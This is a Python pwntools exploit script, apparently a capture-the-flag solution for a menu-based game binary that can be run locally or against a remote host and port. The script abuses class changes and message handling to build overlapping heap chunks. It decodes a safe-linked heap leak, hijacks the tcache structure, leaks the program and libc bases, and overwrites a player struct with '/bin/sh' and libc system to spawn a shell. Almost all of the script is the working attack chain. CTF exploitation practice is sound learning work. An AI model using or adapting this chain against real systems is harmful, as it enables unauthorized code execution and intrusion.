from pwn import *
import sys
#Cre: vilex1337

# python3 solve.py                 local binary
# python3 solve.py <host> <port>   remote

_path = "./chall_patched"
context.binary = exe = ELF(_path, checksec=False)
libc = ELF("./libc.so.6", checksec=False)

def conn():
    if len(sys.argv) == 3:
        return remote(sys.argv[1], int(sys.argv[2]))
    return exe.process()

def p(_data, _arch = 64, endian = 'little'):
    switcher = {
        64: p64(_data & 0xffffffffffffffff, endian),
        32: p32(_data & 0xffffffff, endian),
        16: p16(_data & 0xffff, endian),
        8:  p8(_data & 0xff, endian)
    }
    return switcher[_arch]

chall = conn()

def sla(rgx, _data):
    chall.sendlineafter(rgx, _data)

def sa(rgx, _data):
    chall.sendafter(rgx, _data)

def check():
    chall.interactive()
    exit()

def signup(_class):
    sla(b'Enter choice: ', b'1')
    sla(b'Enter choice: ', str(_class).encode())

def viewinfo():
    sla(b'Enter choice: ', b'2')

def upstat(stat, amount, _skip = False):
    if _skip:
        ret = b'3\n' + str(stat).encode() + b'\n' + str(amount).encode() + b'\n'
        return ret
    sla(b'Enter choice: ', b'3')
    sla(b'Enter choice: ', str(stat).encode())
    sla(b'Enter amount: ', str(amount).encode())

def upskill(_skip = False):
    if _skip:
        ret = b'4\n'
        return ret
    sla(b'Enter choice: ', b'4')

def changeclass(new_class):
    sla(b'Enter choice: ', b'5')
    sla(b'Enter choice: ', str(new_class).encode())

def fight(ene_type, payload, _skip = False):
    if _skip:
        ret = b'6\n' + str(ene_type).encode() + b'\n' + payload + b'\n'
        return ret
    sla(b'Enter choice: ', b'6')
    sla(b'Choose enemy type (1-5): ', str(ene_type).encode())
    sla(b'Enter skill sequence (1=melee, 2=blast, 3=special): ', payload)

def msg(message):
    sla(b'Enter choice: ', b'7')
    sa(b'(up to 1023 bytes): ', message)

def viewmsg():
    sla(b'Enter choice: ', b'8')

def delbroad():
    sla(b'Enter choice: ', b'9')

def exit_func():
    sla(b'Enter choice: ', b'10')

def farm():
    for i in range(10):
        fight(1, b'2323232323232323232323232323232323232323232323')
    upstat(1, 1000 // 20)
    for j in range(10):
        fight(4, b'2323232323232323232323232323232323232323232323')

def main():
    #create overlapped chunk
    signup(2)
    farm()
    for i in range(4150 // 200):
        changeclass(1)
        changeclass(3)
    changeclass(1)
    msg(b'z' * 0x38)
    changeclass(3)
    changeclass(2)
    msg(b'z' * 0x38)
    changeclass(3)
    msg(b'x' * 0x38)
    upstat(1, 4000 // 20)
    fight(3, b'11111111111111111111111111111')
    for i in range(4):
        msg(b'p' * 0x30)
    delbroad()
    changeclass(3)
    fight(4, b'1111111111')
    for i in range(3):
        msg(b'q' * 0x30)
    msg(b'x' * 0x100)
    msg(b'x' * 0x30)
    changeclass(3)

    #Leak heap
    viewmsg()
    chall.recvuntil(b'From [')
    _heap_xored = int.from_bytes(chall.recv(6), 'little')
    _heap = _heap_xored >> (12 *3)
    _heap = (_heap << 12) | (_heap ^ ((_heap_xored >> (12 * 2)) & 0xfff))
    _heap = (_heap << 12) | ((_heap & 0xfff) ^ ((_heap_xored >> 12) & 0xfff))
    _heap = (_heap << 12) | ((_heap & 0xfff) ^ (_heap_xored & 0xfff))
    log.info(f"Heap xored: {hex(_heap_xored)}")
    log.info(f"Heap: {hex(_heap)}")
    _heap >>= 12
    msg(b'x' * 0x100)
    fight(1, b'1111111')
    target = (_heap << 12) + 0x10
    msg(p(target) * (0x30 >> 3))
    changeclass(3)

    #Take control Tcache struct
    payload = b''
    #Clean tcache
    payload += p(0x0001000000000000)
    payload += p(0x0001000100010001) * 0xf
    # 0x20, 0x30, 0x40 = 0
    payload += p(0) * 3
    # 0x50 = leak main (overwrite message) // p(address leak) + p(0) then showmsg
    payload += p((_heap << 12) + 0x410)
    # 0x60 = leak libc (overwrite message) // p(address leak) + p(0) then showmsg
    payload += p((_heap << 12) + 0x410)
    payload += p(0) * 2
    # 0x90 = overwrite current player
    payload += p((_heap << 12) + 0x2a0)
    payload += b'\x00' * (0x280 - len(payload))
    msg(payload)
    fight(2, b'1111111111')

    #overwrite message struct to leak main
    payload = p((_heap << 12) + 0x308) + p(0)
    payload += b'\x00' * (0x40 - len(payload))
    msg(payload)
    viewmsg()
    chall.recvuntil(b'Msg [1]: ')
    main_base = int.from_bytes(chall.recv(6), 'little') - 0x7160
    log.info(f"Main leak: {hex(main_base)}")

    #overwrite message struct to leak libc
    payload = p(main_base + 0x7020) + p(0)
    payload += b'\x00' * (0x50 - len(payload))
    msg(payload)
    viewmsg()
    chall.recvuntil(b'Msg [2]: ')
    libc.address = int.from_bytes(chall.recv(6), 'little') - 0x2045c0
    log.info(f"Libc leak: {hex(libc.address)}")

    #overwrite current player
    payload = b'/bin/sh\x00' * (0x68 >> 3)
    payload += p((_heap << 12) + 0x310 - 0x38)
    payload += p(libc.sym['system']) * 2
    payload += b'\x00' * (0x82 - len(payload))
    msg(payload)
    viewinfo()
    check()

if __name__ == "__main__":
    main()
